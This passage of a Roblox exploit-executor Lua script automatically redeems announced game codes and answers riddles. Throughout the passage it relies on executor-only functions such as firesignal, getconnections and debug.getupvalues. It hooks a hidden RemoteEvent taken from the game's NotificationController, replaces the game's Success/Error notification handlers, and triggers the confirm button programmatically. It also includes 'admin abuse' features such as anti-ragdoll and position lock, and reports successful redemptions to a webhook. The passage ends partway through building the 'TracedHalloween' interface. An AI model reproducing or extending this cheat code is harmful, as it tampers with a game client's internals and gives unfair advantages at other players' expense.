    local allowed = {how = true, many = true, what = true, is = true, are = true, there = true,
        the = true, a = true, an = true, number = true, of = true, exist = true, exists = true,
        existence = true, count = true, counts = true, total = true, with = true, ["in"] = true,
        ["for"] = true, per = true, mutation = true, mutations = true, default = true, normal = true}
    for _, candidate in ipairs(mutationCandidates) do
        local text = liveNormalize(candidate.key)
        for token in text:gmatch("%w+") do allowed[token] = true end
    end
    for token in remainder:gmatch("%w+") do
        if not allowed[token] then return nil, animalName .. " exist count", true end
    end
    local ok, record = pcall(data.publicCounts.TryIndex, data.publicCounts, {"data", animalKey})
    if not ok or type(record) ~= "table" then return nil, animalName .. " exist count", true end
    local value
    if mutationKey then
        local mutations = record.mutations
        value = type(mutations) == "table" and mutations[mutationKey] or nil
        -- A missing named mutation is unknown; never fall back to total_exists.
        if value == nil then return nil, animalName .. " " .. tostring(mutationKey) .. " exist count", true end
    else
        value = record.total_exists
        if value == nil then return nil, animalName .. " total exist count", true end
    end
    return tostring(value), animalName .. " " .. (mutationKey or "total") .. " exist count", true
end
local function submitCode(code, callback)
    local box, confirm = codeBox, codeButton
    local isRiddle = riddleSolver and riddleSolver.pending and riddleSolver.pending.code == code
    local record = {at = os.clock(), outcome = "pending",
        replay = state.retypeSafety and state.retypeReplay and state.retypeReplay.generation or nil}
    state.submissionLedger[code] = record
    local function completed(success, message)
        local lower = tostring(message or ""):lower()
        if success then record.outcome = "success"
        elseif lower == "textbox rejected the code" or lower == "confirm button could not be activated" then record.outcome = "local"
        elseif lower:find("invalid code", 1, true) or lower:find("code is invalid", 1, true)
            or (isRiddle and (lower:find("invalid", 1, true) or lower:find("incorrect", 1, true)))
            or (lower:find("already", 1, true) and (lower:find("redeem", 1, true) or (isRiddle and lower:find("used", 1, true))))
            or lower:find("expired", 1, true) or lower:find("sold out", 1, true)
            or lower:find("please wait", 1, true) or lower:find("cooldown", 1, true)
            or lower:find("too fast", 1, true) or lower:find("try again later", 1, true) then record.outcome = "definite"
        else record.outcome = "uncertain" end
        callback(success, message)
    end
    flight = {callback = completed, box = box, code = code}
    box.Text = code
    if box.Text ~= code then flight = nil completed(false, "Textbox Rejected The Code") return end
    local ok = pcall(firesignal, confirm.Activated)
    if not ok then flight = nil completed(false, "Confirm Button Could Not Be Activated") end
end
engine = createEngine(Config, {
    now = os.clock, after = after, defer = defer, cancel = cancelJob,
    changed = requestRefresh, ready = adapterReady,
    clearTextbox = function()
        if codeBox and codeBox.Parent and codeBox.Active and not flight then codeBox.Text = "" end
    end,
    submit = submitCode,
    skipReplayCode = function(code) return state.skipReplayCode and state.skipReplayCode(code) end,
}, saved)
state.engine = engine
riddleSolver = createRiddleSolver(Config, {
    now = os.clock, after = after, defer = defer, cancel = cancelJob, changed = requestRefresh,
    currentDate = createRiddleCalendar(Config), dynamicAnswer = liveRiddleAnswer,
    ready = adapterReady, submit = submitCode,
    skipReplayCode = function(code) return state.skipReplayCode and state.skipReplayCode(code) end,
    finished = function(result)
        if #riddleSolver.entries > 0 then return end
        engine:finishRiddle(result)
        if engine.autoWaiting then riddleSolver:setArmed(false) end
        requestRefresh()
    end,
    redeemed = engine.redeemed,
    clearTextbox = function() if codeBox and codeBox.Parent and codeBox.Active and not flight then codeBox.Text = "" end end,
}, saved)
state.riddleSolver = riddleSolver
state.fps = createFPSController(function(f)
    if not state.alive then return end
    fpsButton.Text = f.busy and "Boosting..." or (f.enabled and "FPS Boost On" or "FPS Boost")
    fpsButton:SetAttribute("on", f.enabled)
    gui:SetAttribute("fps_boost", f.enabled)
    gui:SetAttribute("fps_boost_busy", f.busy)
    gui:SetAttribute("fps_textures_removed", f.textures)
    gui:SetAttribute("fps_properties_changed", f.changedProperties)
    gui:SetAttribute("fps_tracks_stopped", f.stoppedTracks)
    refresh()
    if state.persistSettings then state.persistSettings() end
end)
connect(fpsButton.Activated, function() state.fps:setEnabled(not state.fps.enabled) end)
state.config = Config
state.snapshot = function()
    local snapshot = engine:snapshot()
    snapshot.fpsBoost = state.fps.enabled
    snapshot.webhook = redemptionWebhook and redemptionWebhook:snapshot() or {}
    snapshot.riddleEnabled = riddleSolver.enabled
    snapshot.riddleBeforeAuto = state.riddleBeforeAuto
    snapshot.submissionLedger = state.submissionLedger
    snapshot.riddleSettings = riddleSolver.settings
    snapshot.learnedFacts = riddleSolver.learned
    snapshot.currentBrainrotFactRevision = riddleSolver.currentBrainrotFactRevision
    snapshot.riddleFactRevision = riddleSolver.riddleFactRevision
    snapshot.riddleRarityFactRevision = riddleSolver.riddleRarityFactRevision
    snapshot.riddleBirthDateFactRevision = riddleSolver.riddleBirthDateFactRevision
    snapshot.riddleLuckyBlockFactRevision = riddleSolver.riddleLuckyBlockFactRevision
    snapshot.riddleColorFactRevision = riddleSolver.riddleColorFactRevision
    snapshot.riddleRedeemed = riddleSolver.redeemed
    snapshot.adminAbuse = adminHelper and adminHelper:snapshot() or {}
    snapshot.width, snapshot.height, snapshot.x, snapshot.y = state.width, state.height, state.x, state.y
    snapshot.collapsed = state.collapsed
    snapshot.senderPosition, snapshot.senderCollapsed = senderPosition, senderCollapsed
    snapshot.senderOpen = senderWindow.Visible and not senderClosing
    return snapshot
end
connect(close.Activated, function()
    -- When the Traced shell is active, this button returns to it instead of
    -- shutting down the preserved Aetherion feature controllers.
    if state.externalShell then
        panel.Visible = false
        shadow.Visible = false
        state.externalShell.Enabled = true
        return
    end
    if state.closing then return end
    if state.persistSettings then state.persistSettings(true) end
    state.closing = true
    engine:stop()
    riddleSolver:stop()
    if adminHelper then adminHelper:stop() end
    pointer, senderPointer = nil, nil
    announcementBox:ReleaseFocus()
    for _, connection in ipairs(state.connections) do connection:Disconnect() end
    local targetSize = panel.Size - UDim2.fromOffset(12, 12)
    local targetPosition = panel.Position + UDim2.fromOffset(6 * scale.Scale, 6 * scale.Scale)
    animate(panel, {GroupTransparency = 1, Size = targetSize, Position = targetPosition}, 0.22)
    animate(shadow, {BackgroundTransparency = 1, Size = targetSize,
        Position = targetPosition + UDim2.fromOffset(0, 5)}, 0.22)
    if senderWindow.Visible then animate(senderWindow, {GroupTransparency = 1}, 0.18) end
    if senderShadow.Visible then animate(senderShadow, {BackgroundTransparency = 1}, 0.18) end
    for _, tool in ipairs(toolWindows) do
        if tool.window.Visible then animate(tool.window, {GroupTransparency = 1}, 0.18) end
        if tool.shadow.Visible then animate(tool.shadow, {BackgroundTransparency = 1}, 0.18) end
    end
    after(0.24, state.stop)
end)
connect(gui.Destroying, function() if state.alive then state.stop() end end)
local objectRefreshQueued = false
connect(playerGui.DescendantAdded, function(child)
    if child.Name == "Codes" or child.Name == "TextBox" or child.Name == "Confirm" then
        if objectRefreshQueued then return end
        objectRefreshQueued = true
        defer(function()
            objectRefreshQueued = false
            if state.alive then refreshCodeObjects() engine:wake() end
        end)
    end
end)

state.settingsRestoring = true
state.syncAutoSolver = function()
    if not engine or not riddleSolver then return end
    if engine.autoMode then
        state.wasAutoMode = true
        local active = engine.autoRiddle == true
        if riddleSolver.enabled ~= active then riddleSolver:setEnabled(active, active)
        elseif riddleSolver.armed ~= active then riddleSolver:setArmed(active) end
    elseif state.wasAutoMode then
        state.wasAutoMode = false
        riddleSolver:setEnabled(state.riddleBeforeAuto, true)
    end
end
state.skipReplayCode = function(code)
    local record = state.submissionLedger[code]
    if not record then return false end
    if record.outcome == "pending" or record.outcome == "uncertain" then return true end
    local generation = state.retypeReplay and state.retypeReplay.generation
    return state.retypeSafety and record.outcome ~= "local" and record.replay ~= generation
end
state.persistSettings = function(immediate)
    if not state.alive or state.closing or state.settingsRestoring or not engine or not riddleSolver then return end
    local function writePreferences()
        state.settingsJob = nil
        if not state.alive or state.closing then return end
        local value = engine:snapshot()
        if engine.autoMode and engine.manualBeforeAuto then
            local manual = engine.manualBeforeAuto
            value.enabled, value.guess, value.partsMode = manual.enabled, manual.guess, manual.partsMode
            value.partsModeBeforeGuess = manual.partsModeBeforeGuess
        end
        if engine.autoMode then value.riddleEnabled = state.riddleBeforeAuto
        else value.riddleEnabled = riddleSolver.enabled end
        value.riddleBeforeAuto = state.riddleBeforeAuto
        value.riddleSettings = riddleSolver.settings
        value.fpsBoost = state.fps and state.fps.enabled or false
        value.adminAbuse = adminHelper and adminHelper:snapshot() or {}
        local ok, reason = env.__aetherion_settings_store:save(value)
        if gui and gui.Parent then
            gui:SetAttribute("settings_saved", ok)
            gui:SetAttribute("settings_save_status", reason)
        end
    end
    if immediate then
        if state.settingsJob then cancelJob(state.settingsJob) state.settingsJob = nil end
        writePreferences()
    elseif not state.settingsJob then state.settingsJob = after(0.2, writePreferences) end
end
state.routeAnnouncement = function(replayed, ...)
    if not state.alive or not engine or not riddleSolver then return false end
    local message, _, _, location, sender, _, remove = ...
    if remove or location ~= "Top" or type(message) ~= "string" or tonumber(sender) ~= Config.SammyUserId then return false end
    if not replayed then state.retypeSafety = false end
    local plain = message:gsub("<[^>]*>", ""):gsub("&apos;", "'"):gsub("&amp;", "&")
    local lower = plain:lower()
    local riddleMarker = lower:find("%f[%w_]riddle%f[^%w_]") ~= nil
    local codeMarker = lower:find("%f[%w_]use%s+code%f[^%w_]")
        or lower:find("%f[%w_]code%s+is%f[^%w_]")
    if engine.autoMode and riddleMarker then
        if not engine:startRiddle() then return false end
        state.syncAutoSolver()
        local _, control = riddleSolver:observe(...)
        if not control then riddleSolver:receive(...) end
        return true
    end
    if engine.autoMode and codeMarker then
        local accepted = engine:receive(...)
        if accepted then state.syncAutoSolver() end
        return accepted
    end
    if engine.enabled and not engine.autoRiddle and not riddleSolver.armed
        and plain:match("^[A-Za-z0-9]+$") and not riddleMarker then return engine:receive(...) end
    local learned = riddleSolver:learn(...)
    local marked, control = riddleSolver:observe(...)
    if control or (learned and riddleSolver.enabled and riddleSolver.armed) then return true end
    local handled = riddleSolver:receive(...)
    if not marked and not handled then return engine:receive(...) end
    return handled or marked
end
state.retypeReplay = createRetypeReplay(Config, {
    now = os.clock,
    blocked = function()
        return flight ~= nil or engine.pending ~= nil or riddleSolver.pending ~= nil,
            "A Game Request Is Still Pending"
    end,
    modeEnabled = function() return engine.enabled or engine.autoMode or riddleSolver.enabled end,
    beginBatch = function() state.retypeBatch, state.retypeSafety = true, true end,
    resetCollections = function()
        engine:clear(false)
        riddleSolver:prepareRetype()
        riddleSolver:setArmed(riddleSolver.enabled and not engine.autoMode)
    end,
    dispatch = function(...) state.routeAnnouncement(true, ...) end,
    endBatch = function(ok)
        state.retypeBatch = false
        if ok then engine:wake() riddleSolver:wake() end
        requestRefresh()
    end,
})
connect(retypeButton.Activated, function()
    ensureSetup()
    local ok, reason = state.retypeReplay:run()
    if not ok then engine.status = reason requestRefresh() end
end)
if engine.autoMode then state.syncAutoSolver()
elseif saved.riddleEnabled == true then riddleSolver:setEnabled(true, true) end

local announcementConnection
local function bindNotificationRemote()
    if not notification or type(notification.Start) ~= "function" then return false end
    local ok, upvalues = pcall(debug.getupvalues, notification.Start)
    if not ok then return false end
    local found
    for _, value in pairs(upvalues) do
        if typeof(value) == "Instance" and value:IsA("RemoteEvent") and value:IsDescendantOf(ReplicatedStorage) then
            if found and found ~= value then readyReason = "announcement event is ambiguous" return false end
            found = value
        end
    end
    if not found then return false end
    if notificationRemote == found and announcementConnection and announcementConnection.Connected then return true end
    if announcementConnection then announcementConnection:Disconnect() end
    notificationRemote = found
    announcementConnection = connect(found.OnClientEvent, function(...)
        state.retypeReplay:capture(...)
        state.routeAnnouncement(false, ...)
    end)
    gui:SetAttribute("announcement_remote", found:GetFullName())
    connect(found.AncestryChanged, function()
        if state.alive and not found:IsDescendantOf(ReplicatedStorage) and notificationRemote == found then
            announcementConnection:Disconnect()
            notificationRemote = nil
            readyReason = "announcement event changed · reconnecting"
            defer(function() bindNotificationRemote() engine:wake() if riddleSolver then riddleSolver:clear() end end)
        end
    end)
    return true
end
local function installResponses()
    if state.responsesConnected then return end
    local expectedSource = codesScript:GetFullName()
    for _, name in ipairs({"Success", "Error"}) do
        local original = notification[name]
        if type(original) ~= "function" then error("notification response methods changed") end
        local wrapper
        wrapper = function(self, message, ...)
            local caller = debug.info(2, "s")
            local pending = flight
            -- Only the actual CodesController response belongs to this attempt.
            -- Normal notifications and other controllers are forwarded without collection.
            if state.alive and pending and caller == expectedSource and not pending.box.Active then
                local code, nativeMessage = pending.code, tostring(message or "")
                local reporter, isSuccess = redemptionWebhook, name == "Success"
                flight = nil
                local ok, err = pcall(pending.callback, isSuccess, nativeMessage)
                if not ok then warn("Aetherion Auto Code Redeemer: " .. tostring(err)) end
                if isSuccess and reporter then
                    local reported = pcall(reporter.successful, reporter, code, nativeMessage)
                    if not reported then warn("Aetherion Auto Code Redeemer: Webhook Reporting Failed") end
                end
            end
            return original(self, message, ...)
        end
        notification[name] = wrapper
        table.insert(state.restore, function() if notification[name] == wrapper then notification[name] = original end end)
    end
    state.responsesConnected = true
end
state.lifecycle = {
    state = state, engine = engine, rep = ReplicatedStorage, refresh = refresh,
    resolve = resolve, connect = connect, after = after, defer = defer,
    bind = bindNotificationRemote, installResponses = installResponses,
    refreshCodeObjects = refreshCodeObjects,
}
state.lifecycle.capable = function(c)
    return type(firesignal) == "function" and type(getconnections) == "function"
        and type(debug.getupvalues) == "function"
end
state.lifecycle.applyControllers = function(c)
    codesScript, notification = c.codesScript, c.notification
end
state.lifecycle.applyFlags = function(c)
    codesFlags = c.codesFlags
end
state.lifecycle.failCapability = function(c)
    readyReason = "Executor Needs Firesignal, Getconnections And Debug.getupvalues"
    c.engine.status = readyReason c.refresh()
end
state.lifecycle.failResponses = function(c, err)
    c.engine.status = "Response Listener Unavailable"
    gui:SetAttribute("error", tostring(err)) c.refresh()
end
state.lifecycle.finish = function(c)
    if notificationRemote then readyReason = nil end
    c.engine:wake() c.refresh()
end
state.lifecycle.controllers = function(c)
    local controllers = c.rep:WaitForChild("Controllers", 15)
    local noticeScript = controllers and controllers:WaitForChild("NotificationController", 15)
    c.codesScript = controllers and controllers:WaitForChild("CodesController", 15)
    if not c.state.alive then return false end
    if not noticeScript or not c.codesScript then
        c.engine.status = "Game Controllers Unavailable" c.refresh() return false
    end
    local ok, result = pcall(require, noticeScript)
    if not c.state.alive then return false end
    if not ok or type(result) ~= "table" then
        c.engine.status = "Notification Controller Unavailable" c.refresh() return false
    end
    c.notification = result c.applyControllers(c)
    return true
end
state.lifecycle.flags = function(c)
    local flagsScript = c.resolve(c.rep, {"Shared", "Flags", "CodesFlags"})
    if flagsScript then pcall(function() c.codesFlags = require(flagsScript) end) end
    c.applyFlags(c)
    if not c.codesFlags or not c.codesFlags.Enabled or not c.codesFlags.Enabled.Changed then return end
    local function updateCodesEnabled()
        local ok, value = pcall(function() return c.codesFlags.Enabled:Get() end)
        codesEnabled = ok and value == true c.engine:wake()
    end
    c.connect(c.codesFlags.Enabled.Changed, updateCodesEnabled)
    updateCodesEnabled()
end
state.lifecycle.announcement = function(c)
    if c.bind() then return end
    c.engine.status = "Waiting For The Announcement Event"
    for retry = 1, 5 do
        c.after(retry * 2, function()
            if c.bind() then
                c.engine.status = c.engine.enabled and "waiting for announcement..." or "auto redeem off"
                c.refresh() c.engine:wake()
            end
        end)
    end
end
state.lifecycle.network = function(c)
    local netContainer = c.resolve(c.rep, {"Packages", "Net"})
    if not netContainer then return end
    c.connect(netContainer.ChildAdded, function(child)
        if child:IsA("RemoteEvent") then c.defer(function() c.bind() c.engine:wake() end) end
    end)
end
state.lifecycle.run = function(c)
    if not c.capable(c) then c.failCapability(c) return end
    if not c.controllers(c) then return end
    c.flags(c)
    local connected, err = pcall(c.installResponses)
    if not connected then c.failResponses(c, err) return end
    c.refreshCodeObjects()
    c.announcement(c)
    c.network(c)
    c.finish(c)
end
local function setup()
    return state.lifecycle.run(state.lifecycle)
end
local setupStarted = false
ensureSetup = function()
    if setupStarted or not state.alive then return end
    setupStarted = true
    defer(function()
        local ok, err = pcall(setup)
        if not ok then
            gui:SetAttribute("error", tostring(err))
            engine.status = "Connection Setup Failed"
            refresh()
        end
        if not state.responsesConnected then setupStarted = false end
    end)
end
content.Visible, profile.Visible = not state.collapsed, not state.collapsed
senderBody.Visible = not senderCollapsed
fit(false)
refresh()
if saved.fpsBoost == true then state.fps:setEnabled(true) end
if saved.adminAbuse and (saved.adminAbuse.antiRagdoll or saved.adminAbuse.lockPosition) then loadHelperRuntime() end
if saved.adminAbuse and saved.adminAbuse.lockPosition then adminHelper:setLockPosition(true) end
state.settingsRestoring = false
state.persistSettings(true)
ensureSetup() -- Capture recent trusted announcements even while the switches are off.
animate(panel, {GroupTransparency = 0}, 0.28)


-- TracedHalloween visual interface, wired to the preserved Aetherion controllers.
local tracedUI = (function()


local G = {}

-- TracedHalloween (ScreenGui)
G.TracedHalloween = Instance.new("ScreenGui")
G.TracedHalloween.Name = "TracedHalloween"
G.TracedHalloween.ResetOnSpawn = false
G.TracedHalloween.DisplayOrder = 250
G.TracedHalloween.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

-- Main (Frame)
G.Main = Instance.new("Frame")
G.Main.Name = "Main"
G.Main.Active = true
G.Main.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Main.BorderSizePixel = 0
G.Main.ClipsDescendants = true
G.Main.Position = UDim2.new(1, -340, 0.5, -299)
G.Main.Size = UDim2.new(0, 316, 0, 598)
G.Main.Parent = G.TracedHalloween

-- UICorner (UICorner)
G.UICorner = Instance.new("UICorner")
G.UICorner.CornerRadius = UDim.new(0, 14)
G.UICorner.Parent = G.Main

-- UIGradient (UIGradient)
G.UIGradient = Instance.new("UIGradient")
G.UIGradient.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(20, 12, 30)), ColorSequenceKeypoint.new(0.69999998807907104, Color3.fromRGB(8, 6, 11)), ColorSequenceKeypoint.new(1, Color3.fromRGB(13, 9, 18))})
G.UIGradient.Rotation = 90
G.UIGradient.Parent = G.Main

-- UIStroke (UIStroke)
G.UIStroke = Instance.new("UIStroke")
G.UIStroke.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke.Thickness = 1.5
G.UIStroke.Transparency = 0.44890698790550232
G.UIStroke.Parent = G.Main

-- Pop (UIScale)
G.Pop = Instance.new("UIScale")
G.Pop.Name = "Pop"
G.Pop.Parent = G.Main

-- Frame (Frame)
G.Frame = Instance.new("Frame")
G.Frame.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame.BorderSizePixel = 0
G.Frame.Size = UDim2.new(1, 0, 0, 44)
G.Frame.Parent = G.Main

-- UICorner_2 (UICorner)
G.UICorner_2 = Instance.new("UICorner")
G.UICorner_2.CornerRadius = UDim.new(0, 14)
G.UICorner_2.Parent = G.Frame

-- Frame_2 (Frame)
G.Frame_2 = Instance.new("Frame")
G.Frame_2.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_2.BorderSizePixel = 0
G.Frame_2.Position = UDim2.new(0, 0, 1, -14)
G.Frame_2.Size = UDim2.new(1, 0, 0, 14)
G.Frame_2.Parent = G.Frame

-- Frame_3 (Frame)
G.Frame_3 = Instance.new("Frame")
G.Frame_3.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_3.BorderSizePixel = 0
G.Frame_3.Position = UDim2.new(0, 0, 1, -1)
G.Frame_3.Size = UDim2.new(1, 0, 0, 1)
G.Frame_3.ZIndex = 2
G.Frame_3.Parent = G.Frame

-- UIGradient_2 (UIGradient)
G.UIGradient_2 = Instance.new("UIGradient")
G.UIGradient_2.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 0.30000001192092896, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_2.Parent = G.Frame_3

-- Frame_4 (Frame)
G.Frame_4 = Instance.new("Frame")
G.Frame_4.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_4.BorderSizePixel = 0
G.Frame_4.Position = UDim2.new(0, 145, 1, -1)
G.Frame_4.Size = UDim2.new(0, 70, 0, 1)
G.Frame_4.ZIndex = 3
G.Frame_4.Parent = G.Frame

-- UIGradient_3 (UIGradient)
G.UIGradient_3 = Instance.new("UIGradient")
G.UIGradient_3.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1, 0), NumberSequenceKeypoint.new(0.5, 0.15000000596046448, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_3.Parent = G.Frame_4

-- ImageLabel (ImageLabel)
G.ImageLabel = Instance.new("ImageLabel")
G.ImageLabel.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.ImageLabel.BorderSizePixel = 0
G.ImageLabel.Position = UDim2.new(0, 12, 0.5, -12)
G.ImageLabel.Size = UDim2.new(0, 24, 0, 24)
G.ImageLabel.Image = "rbxthumb://type=Asset&id=129730513254619&w=150&h=150"
G.ImageLabel.ScaleType = Enum.ScaleType.Crop
G.ImageLabel.Parent = G.Frame

-- UICorner_3 (UICorner)
G.UICorner_3 = Instance.new("UICorner")
G.UICorner_3.CornerRadius = UDim.new(0, 12)
G.UICorner_3.Parent = G.ImageLabel

-- UIStroke_2 (UIStroke)
G.UIStroke_2 = Instance.new("UIStroke")
G.UIStroke_2.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_2.Thickness = 1.5
G.UIStroke_2.Transparency = 0.20000000298023224
G.UIStroke_2.Parent = G.ImageLabel

-- TextLabel (TextLabel)
G.TextLabel = Instance.new("TextLabel")
G.TextLabel.BackgroundTransparency = 1
G.TextLabel.Position = UDim2.new(0, 44, 0, 0)
G.TextLabel.Size = UDim2.new(1, -262, 1, 0)
G.TextLabel.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextLabel.Text = "TRACED"
G.TextLabel.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel.TextSize = 15
G.TextLabel.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel.Parent = G.Frame

-- Frame_5 (Frame)
G.Frame_5 = Instance.new("Frame")
G.Frame_5.BackgroundColor3 = Color3.fromRGB(116, 186, 96)
G.Frame_5.BorderSizePixel = 0
G.Frame_5.Position = UDim2.new(1, -212, 0.5, -4)
G.Frame_5.Size = UDim2.new(0, 8, 0, 8)
G.Frame_5.Visible = false
G.Frame_5.Parent = G.Frame

-- UICorner_4 (UICorner)
G.UICorner_4 = Instance.new("UICorner")
G.UICorner_4.CornerRadius = UDim.new(0, 4)
G.UICorner_4.Parent = G.Frame_5

-- TextButton (TextButton)
G.TextButton = Instance.new("TextButton")
G.TextButton.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton.BorderSizePixel = 0
G.TextButton.Position = UDim2.new(1, -200, 0.5, -11)
G.TextButton.Size = UDim2.new(0, 38, 0, 22)
G.TextButton.AutoButtonColor = false
G.TextButton.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton.Text = "Rag"
G.TextButton.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton.TextSize = 10
G.TextButton.Parent = G.Frame

-- UICorner_5 (UICorner)
G.UICorner_5 = Instance.new("UICorner")
G.UICorner_5.Parent = G.TextButton

-- UIStroke_3 (UIStroke)
G.UIStroke_3 = Instance.new("UIStroke")
G.UIStroke_3.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_3.Transparency = 0.20000000298023224
G.UIStroke_3.Parent = G.TextButton

-- UIScale (UIScale)
G.UIScale = Instance.new("UIScale")
G.UIScale.Parent = G.TextButton

-- Frame_6 (Frame)
G.Frame_6 = Instance.new("Frame")
G.Frame_6.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_6.BackgroundTransparency = 1
G.Frame_6.BorderSizePixel = 0
G.Frame_6.Size = UDim2.new(1, 0, 1, 0)
G.Frame_6.ZIndex = 4
G.Frame_6.Parent = G.TextButton

-- UICorner_6 (UICorner)
G.UICorner_6 = Instance.new("UICorner")
G.UICorner_6.Parent = G.Frame_6

-- TextButton_2 (TextButton)
G.TextButton_2 = Instance.new("TextButton")
G.TextButton_2.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_2.BorderSizePixel = 0
G.TextButton_2.Position = UDim2.new(1, -157, 0.5, -11)
G.TextButton_2.Size = UDim2.new(0, 38, 0, 22)
G.TextButton_2.AutoButtonColor = false
G.TextButton_2.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_2.Text = "Test"
G.TextButton_2.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_2.TextSize = 10
G.TextButton_2.Parent = G.Frame

-- UICorner_7 (UICorner)
G.UICorner_7 = Instance.new("UICorner")
G.UICorner_7.Parent = G.TextButton_2

-- UIStroke_4 (UIStroke)
G.UIStroke_4 = Instance.new("UIStroke")
G.UIStroke_4.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_4.Transparency = 0.20000000298023224
G.UIStroke_4.Parent = G.TextButton_2

-- UIScale_2 (UIScale)
G.UIScale_2 = Instance.new("UIScale")
G.UIScale_2.Parent = G.TextButton_2

-- Frame_7 (Frame)
G.Frame_7 = Instance.new("Frame")
G.Frame_7.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_7.BackgroundTransparency = 1
G.Frame_7.BorderSizePixel = 0
G.Frame_7.Size = UDim2.new(1, 0, 1, 0)
G.Frame_7.ZIndex = 4
G.Frame_7.Parent = G.TextButton_2

-- UICorner_8 (UICorner)
G.UICorner_8 = Instance.new("UICorner")
G.UICorner_8.Parent = G.Frame_7

-- TextButton_3 (TextButton)
G.TextButton_3 = Instance.new("TextButton")
G.TextButton_3.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_3.BorderSizePixel = 0
G.TextButton_3.Position = UDim2.new(1, -114, 0.5, -11)
G.TextButton_3.Size = UDim2.new(0, 38, 0, 22)
G.TextButton_3.AutoButtonColor = false
G.TextButton_3.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_3.Text = "Feed"
G.TextButton_3.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_3.TextSize = 10
G.TextButton_3.Parent = G.Frame

-- UICorner_9 (UICorner)
G.UICorner_9 = Instance.new("UICorner")
G.UICorner_9.Parent = G.TextButton_3

-- UIStroke_5 (UIStroke)
G.UIStroke_5 = Instance.new("UIStroke")
G.UIStroke_5.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_5.Transparency = 0.20000000298023224
G.UIStroke_5.Parent = G.TextButton_3

-- UIScale_3 (UIScale)
G.UIScale_3 = Instance.new("UIScale")
G.UIScale_3.Parent = G.TextButton_3

-- Frame_8 (Frame)
G.Frame_8 = Instance.new("Frame")
G.Frame_8.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_8.BackgroundTransparency = 1
G.Frame_8.BorderSizePixel = 0
G.Frame_8.Size = UDim2.new(1, 0, 1, 0)
G.Frame_8.ZIndex = 4
G.Frame_8.Parent = G.TextButton_3

-- UICorner_10 (UICorner)
G.UICorner_10 = Instance.new("UICorner")
G.UICorner_10.Parent = G.Frame_8

-- TextButton_4 (TextButton)
G.TextButton_4 = Instance.new("TextButton")
G.TextButton_4.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_4.BorderSizePixel = 0
G.TextButton_4.Position = UDim2.new(1, -71, 0.5, -11)
G.TextButton_4.Size = UDim2.new(0, 38, 0, 22)
G.TextButton_4.AutoButtonColor = false
G.TextButton_4.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_4.Text = "Settings"
G.TextButton_4.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_4.Parent = G.Frame

-- UICorner_11 (UICorner)
G.UICorner_11 = Instance.new("UICorner")
G.UICorner_11.Parent = G.TextButton_4

-- UIStroke_6 (UIStroke)
G.UIStroke_6 = Instance.new("UIStroke")
G.UIStroke_6.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_6.Transparency = 0.20000000298023224
G.UIStroke_6.Parent = G.TextButton_4

-- UIScale_4 (UIScale)
G.UIScale_4 = Instance.new("UIScale")
G.UIScale_4.Parent = G.TextButton_4

-- Frame_9 (Frame)
G.Frame_9 = Instance.new("Frame")
G.Frame_9.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_9.BackgroundTransparency = 1
G.Frame_9.BorderSizePixel = 0
G.Frame_9.Size = UDim2.new(1, 0, 1, 0)
G.Frame_9.ZIndex = 4
G.Frame_9.Parent = G.TextButton_4

-- UICorner_12 (UICorner)
G.UICorner_12 = Instance.new("UICorner")
G.UICorner_12.Parent = G.Frame_9

-- TextButton_5 (TextButton)
G.TextButton_5 = Instance.new("TextButton")
G.TextButton_5.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_5.BorderSizePixel = 0
G.TextButton_5.Position = UDim2.new(1, -28, 0.5, -11)
G.TextButton_5.Size = UDim2.new(0, 22, 0, 22)
G.TextButton_5.AutoButtonColor = false
G.TextButton_5.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_5.Text = ""
G.TextButton_5.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_5.TextSize = 12
G.TextButton_5.Parent = G.Frame

-- UICorner_13 (UICorner)
G.UICorner_13 = Instance.new("UICorner")
G.UICorner_13.Parent = G.TextButton_5

-- UIStroke_7 (UIStroke)
G.UIStroke_7 = Instance.new("UIStroke")
